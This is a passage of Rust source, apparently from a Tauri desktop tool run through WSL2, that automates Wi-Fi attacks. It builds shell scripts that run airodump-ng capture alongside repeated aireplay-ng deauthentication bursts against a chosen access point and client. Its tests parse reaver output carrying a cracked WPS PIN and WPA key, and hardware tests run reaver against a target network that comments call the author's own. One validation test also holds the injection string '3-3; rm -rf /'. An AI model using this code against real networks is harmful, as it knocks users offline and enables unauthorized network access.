        Some(c) => return LinuxCaptureResult { message: format!("❌ MAC cliente inválida: {c}"), ..Default::default() },
        None => String::new(),
    };
    let busid = match antenna_busid() {
        Ok(b) => b,
        Err(e) => return LinuxCaptureResult { message: format!("❌ {e}"), ..Default::default() },
    };

    let win_out = std::env::temp_dir().join(format!("uifipill_linux_cap_{}.pcap", std::process::id()));
    let wsl_out = win_path_to_wsl(&win_out.to_string_lossy());
    let deauth_cmd = if deauth_count > 0 {
        format!(
            "(sleep 4; for n in 1 2 3; do aireplay-ng --deauth {deauth_count} -a {bssid} {client_arg}\"$iface\" >>/tmp/uifipill_deauth.log 2>&1 || true; sleep 3; done) & deauth_pid=$!;"
        )
    } else {
        "deauth_pid=;".to_string()
    };

    // Detener (mismo fichero de cancelación que reaver/airplay): el bucle
    // sondea la bandera y mata airodump-ng sin esperar a los `seconds`.
    let (cancel_file, cancel_wsl) = linux_cancel_paths();
    let _ = std::fs::remove_file(&cancel_file);
    let script = format!(
        "{}{}iw dev \"$iface\" set channel {channel} 2>/dev/null; \
         rm -f /tmp/uifipill_cap* /tmp/uifipill_deauth.log; \
         timeout {secs} airodump-ng -c {channel} --bssid {bssid} -w /tmp/uifipill_cap --output-format pcap \"$iface\" >/tmp/uifipill_airodump.log 2>&1 & cap_pid=$!; \
         {deauth_cmd} \
         i=0; while [ $i -lt {secs} ] && kill -0 $cap_pid 2>/dev/null; do \
           if [ -f '{cancel_wsl}' ]; then \
             kill $cap_pid 2>/dev/null || true; pkill -P $cap_pid 2>/dev/null || true; \
             pkill -f 'airodump-ng.*uifipill_cap' 2>/dev/null || true; \
             echo CAPTURE_CANCELADO; break; \
           fi; \
           sleep 1; i=$((i+1)); \
         done; \
         wait $cap_pid 2>/dev/null || true; \
         if [ -n \"$deauth_pid\" ]; then kill $deauth_pid 2>/dev/null || true; fi; \
         CAP=$(ls -t /tmp/uifipill_cap*.cap /tmp/uifipill_cap*.pcap /tmp/uifipill_cap*.pcapng 2>/dev/null | head -1); \
         echo CAP_FILE=$CAP; \
         if [ -n \"$CAP\" ] && [ -f \"$CAP\" ]; then cp \"$CAP\" '{wsl_out}' 2>/dev/null && echo COPIED=1 || echo COPIED=0; else echo COPIED=0; fi; \
         echo '--- AIRODUMP ---'; tail -40 /tmp/uifipill_airodump.log 2>/dev/null; \
         echo '--- DEAUTH ---'; tail -20 /tmp/uifipill_deauth.log 2>/dev/null; {}",
        attach_and_iface(&busid),
        SET_MONITOR,
        detach_script(&busid)
    );

    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxCaptureResult { message: sin_antena_message(&out), output: out, ..Default::default() };
            }
            let cancelled = out.contains("CAPTURE_CANCELADO");
            let copied = out.contains("COPIED=1");
            let cap_name = out.lines()
                .find(|l| l.starts_with("CAP_FILE="))
                .map(|l| l.trim_start_matches("CAP_FILE=").trim().to_string())
                .unwrap_or_default();
            let win_path = win_out.to_string_lossy().to_string();
            let exists = win_out.exists() && std::fs::metadata(&win_out).map(|m| m.len() > 24).unwrap_or(false);
            let success = copied && exists && !cancelled;
            let message = if success {
                format!("Captura Linux guardada: {win_path} (origen {cap_name})")
            } else if cancelled {
                format!("Captura Linux cancelada por el usuario (Detener).{}",
                    if exists { format!(" Pcap parcial conservado: {win_path}") } else { String::new() })
            } else if cap_name.is_empty() {
                "airodump-ng no generó archivo de captura".to_string()
            } else {
                format!("Captura generada en Linux ({cap_name}) pero no se copió a Windows")
            };
            LinuxCaptureResult {
                success,
                pcap_path: if success { win_path } else { String::new() },
                message,
                output: out,
            }
        }
        Err(e) => LinuxCaptureResult { message: e, ..Default::default() },
    }
}

#[command]
pub async fn linux_capture_pcap(
    bssid: String,
    channel: u8,
    seconds: Option<u64>,
    deauth_count: Option<u16>,
    client: Option<String>,
) -> LinuxCaptureResult {
    let secs = seconds.unwrap_or(60);
    let deauth = deauth_count.unwrap_or(5);
    tauri::async_runtime::spawn_blocking(move || capture_pcap_blocking(bssid, channel, secs, deauth, client))
        .await
        .unwrap_or_else(|_| LinuxCaptureResult { message: "join error".into(), ..Default::default() })
}
#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn choose_reaver_antenna_2g_rt73_5g_aic() {
        assert_eq!(choose_reaver_antenna(1), "148f:2573");
        assert_eq!(choose_reaver_antenna(14), "148f:2573");
        assert_eq!(choose_reaver_antenna(36), "a69c:8d83");
        assert_eq!(choose_reaver_antenna(149), "a69c:8d83");
    }

    #[test]
    fn iw_scan_parses_bss_signal_ssid_and_security() {
        let text = "\
BSS d8:a7:56:31:bf:13(on wlan0)
\tfreq: 2412
\tsignal: -58.00 dBm
\tcapability: ESS Privacy (0x0411)
\tRSN:
\t\t * Version: 1
\tSSID: La Fory 3H
BSS 44:d4:54:bc:de:f6(on wlan0)
\tfreq: 5180
\tsignal: -74.00 dBm
\tcapability: ESS (0x0401)
\tSSID: sagemcomDEF0
";
        let nets = parse_iw_scan(text);
        assert_eq!(nets.len(), 2);
        assert_eq!(nets[0].bssid, "d8:a7:56:31:bf:13");
        assert_eq!(nets[0].ssid, "La Fory 3H");
        assert_eq!(nets[0].channel, 1);
        assert_eq!(nets[0].signal, -58);
        assert_eq!(nets[0].security, "WPA2");
        assert_eq!(nets[1].channel, 36);
        assert_eq!(nets[1].security, "Abierta");
    }

    #[test]
    fn iw_scan_parses_wps_and_station_count() {
        let text = "\
BSS d8:a7:56:31:bf:13(on wlan0)
\tfreq: 2412.0
\tsignal: -68.00 dBm
\tSSID: La Fory 3H
\tWPS:	 * Version: 1.0
		 * Wi-Fi Protected Setup State: 2 (Configured)
		 * Response Type: 3 (AP)
		 * AP setup locked: 0x01
BSS 00:e0:20:14:89:39(on wlan0)
\tfreq: 2412.0
\tsignal: -80.00 dBm
\tSSID: MiFibra-2F3B_Ext
\tWPS:	 * Version: 1.0
		 * Wi-Fi Protected Setup State: 2 (Configured)
BSS 48:22:54:88:29:d6(on wlan0)
\tfreq: 2427.0
\tsignal: -46.00 dBm
\tSSID: TP-Link_29D6
\tBSS Load:
		 * station count: 4
";
        let nets = parse_iw_scan(text);
        assert_eq!(nets.len(), 3);
        assert!(nets[0].wps_known);
        assert_eq!(nets[0].wps_version, "1.0");
        assert!(nets[0].wps_locked);
        assert!(!nets[0].wps_seen);
        assert_eq!(nets[0].station_count, None);
        assert!(nets[1].wps_known);
        assert_eq!(nets[1].wps_version, "1.0");
        assert!(!nets[1].wps_locked);
        assert!(!nets[1].wps_seen);
        assert!(!nets[2].wps_known);
        assert!(nets[2].wps_seen);
        assert_eq!(nets[2].station_count, Some(4));
        assert_eq!(nets[2].signal, -46);
        assert_eq!(nets[2].channel, 4);
    }

    #[test]
    fn wash_parses_rows_and_skips_header() {
        let text = "\
BSSID               Ch  dBm  WPS  Lck  Vendor    ESSID
--------------------------------------------------------------------------------
44:D4:54:BC:DE:F6    1  -74  2.0  No   Broadcom  sagemcomDEF0
D8:85:5E:4D:74:34    5  -76  2.0  Yes            DIGIFIBRA-C4zF
";
        let w = parse_wash(text);
        assert_eq!(w.len(), 2);
        assert_eq!(w[0].bssid, "44:d4:54:bc:de:f6");
        assert_eq!(w[0].essid, "sagemcomDEF0");
        assert_eq!(w[0].vendor, "Broadcom");
        assert!(!w[0].wps_locked);
        assert!(w[1].wps_locked);
        assert_eq!(w[1].essid, "DIGIFIBRA-C4zF");
    }

    #[test]
    fn airodump_csv_parses_station_section_only() {
        let text = "\
BSSID, First time seen, Last time seen, channel, Speed, Privacy
AA:BB:CC:DD:EE:FF, 2026-12-23 10:00:00, 2026-12-23 10:01:00, 1, 54, WPA2

Station MAC, First time seen, Last time seen, Power, # packets, BSSID, Probed ESSIDs
DE:95:FB:BD:D8:44, 2026-12-23 10:00:00, 2026-12-23 10:01:00, -61, 120, 88:0F:A2:49:39:A4,
";
        let c = parse_airodump_csv(text);
        assert_eq!(c.len(), 1);
        assert_eq!(c[0].mac, "de:95:fb:bd:d8:44");
        assert_eq!(c[0].bssid, "88:0f:a2:49:39:a4");
        assert_eq!(c[0].frames, 120);
        assert_eq!(c[0].signal, -61);
    }

    #[test]
    fn reaver_output_parses_pin_and_psk() {
        let text = "\
[+] Trying pin \"12345670\"
[+] Pin cracked in 42 seconds
[+] WPS PIN: '12345670'
[+] WPA PSK: 'mi-clave-real'
[+] AP SSID: 'La Fory 3H'
";
        let (pin, psk) = parse_reaver_output(text);
        assert_eq!(pin.as_deref(), Some("12345670"));
        assert_eq!(psk.as_deref(), Some("mi-clave-real"));
        let (pin2, psk2) = parse_reaver_output("[!] WPS transaction failed (code: 0x02)");
        assert!(pin2.is_none() && psk2.is_none());
    }

    #[test]
    fn windows_path_translates_to_wsl() {
        assert_eq!(
            win_path_to_wsl("C:\\Users\\x\\AppData\\Local\\Temp\\uifipill_wps_cancel_1.flag"),
            "/mnt/c/Users/x/AppData/Local/Temp/uifipill_wps_cancel_1.flag"
        );
        assert_eq!(win_path_to_wsl("D:\\PROJECTS\\a\\b"), "/mnt/d/PROJECTS/a/b");
    }

    #[test]
    fn busid_validation_rejects_injection() {
        assert!(valid_busid("3-3"));
        assert!(valid_busid("1-2.4"));
        assert!(!valid_busid("3-3; rm -rf /"));
        assert!(!valid_busid(""));
    }
}

#[cfg(test)]
mod e2e_hardware {
    use super::*;

    const TARGET: &str = "d8:a7:56:31:bf:13";

    // E2E real del motor Linux (RT73/WSL2, red propia). No afirma PIN/PSK:
    // puede no haberlos. Log en C:\Users\Public\linux_e2e.log.
    #[tokio::test]
    #[ignore = "E2E hardware: RT73/WSL2 + red propia La Fory 3H"]
    async fn linux_clients_only() {
        let r = linux_clients_scan(0, Some(20)).await;
        println!("CLIENTS: {}\n  únicos: {}\n  salida:\n{}", r.message, r.clients.len(), r.output);
    }

    #[tokio::test]
    #[ignore = "E2E hardware: RT73/WSL2 + red propia La Fory 3H"]
    async fn linux_engine_e2e() {
        let mut log = String::new();

        // El status adjunta/detachea en una sola invocación; el scan/clientes/WPS/
        // reaver vuelven a adjuntar en su misma invocación (con retry).
        let status = linux_engine_status();
        log.push_str(&format!("STATUS: {}\n", status.message));
        assert!(
            status.ready && !status.interfaces.is_empty(),
            "status sin interfaz: {}",
            status.message
        );

        let nets = linux_scan_networks().await;
        log.push_str(&format!("SCAN: {}\n", nets.message));
        if !nets.success {
            log.push_str(&nets.output);
            let _ = std::fs::write(r"C:\Users\Public\linux_e2e.log", &log);
        }
        assert!(nets.success, "scan sin redes: {}", nets.message);
        let target = nets
            .networks
            .iter()
            .find(|n| n.bssid == TARGET)
            .or_else(|| nets.networks.iter().find(|n| n.bssid == "44:d4:54:bc:de:f6"));
        let Some(target) = target else {
            log.push_str("TARGET: no visible (BSSIDs:\n");
            for n in &nets.networks {
                log.push_str(&format!("  {} CH{} {} {}\n", n.bssid, n.channel, n.signal, n.ssid));
            }
            log.push_str(")\n");
let _ = std::fs::write(r"C:\Users\Public\linux_e2e.log", &log);
            panic!("objetivo no visible: {}", nets.message);
        };
        log.push_str(&format!(
            "TARGET: {} CH{} {} {}\n",
            target.bssid, target.channel, target.signal, target.ssid
        ));
        log.push_str(&format!(
            "NETS: {}\n",
            nets.networks
                .iter()
                .map(|n| format!("{} CH{} {} {}", n.bssid, n.channel, n.signal, n.ssid))
                .collect::<Vec<_>>()
                .join("\n")
        ));
        log.push_str(&nets.output);

        let clients = linux_clients_scan(target.channel, Some(20)).await;
        log.push_str(&format!("CLIENTS CH{}: {}\n", target.channel, clients.message));
        log.push_str(&format!("  clientes únicos: {}\n", clients.clients.len()));

        let wps = linux_wps_scan(Some(20)).await;
        log.push_str(&format!("WPS: {}\n", wps.message));
        log.push_str(&format!("  APs WPS: {}\n", wps.wps.len()));

        let reaver = linux_reaver(TARGET.to_string(), target.channel, None, Some(false), Some(90)).await;
        log.push_str(&format!("REAVER: {}\n", reaver.message));
        log.push_str(&format!("  pin/psk presentes: {}/{}\n", reaver.pin.is_some(), reaver.psk.is_some()));
        log.push_str(&reaver.output);

        assert!(!wps.wps.is_empty(), "sin APs WPS en wash");
        assert!(
            reaver.output.contains("Associated with"),
            "reaver no asocio contra La Fory 3H"
        );

        let _ = std::fs::write(r"C:\Users\Public\linux_e2e.log", &log);
        println!("{log}");
    }
}

#[test]
#[ignore]
fn hw_linux_scan_networks() {
    let r = scan_networks_blocking();
    assert!(r.success, "scan falló: {}", r.message);
    assert!(!r.networks.is_empty(), "scan sin redes");
    println!("redes={}", r.networks.len());
}
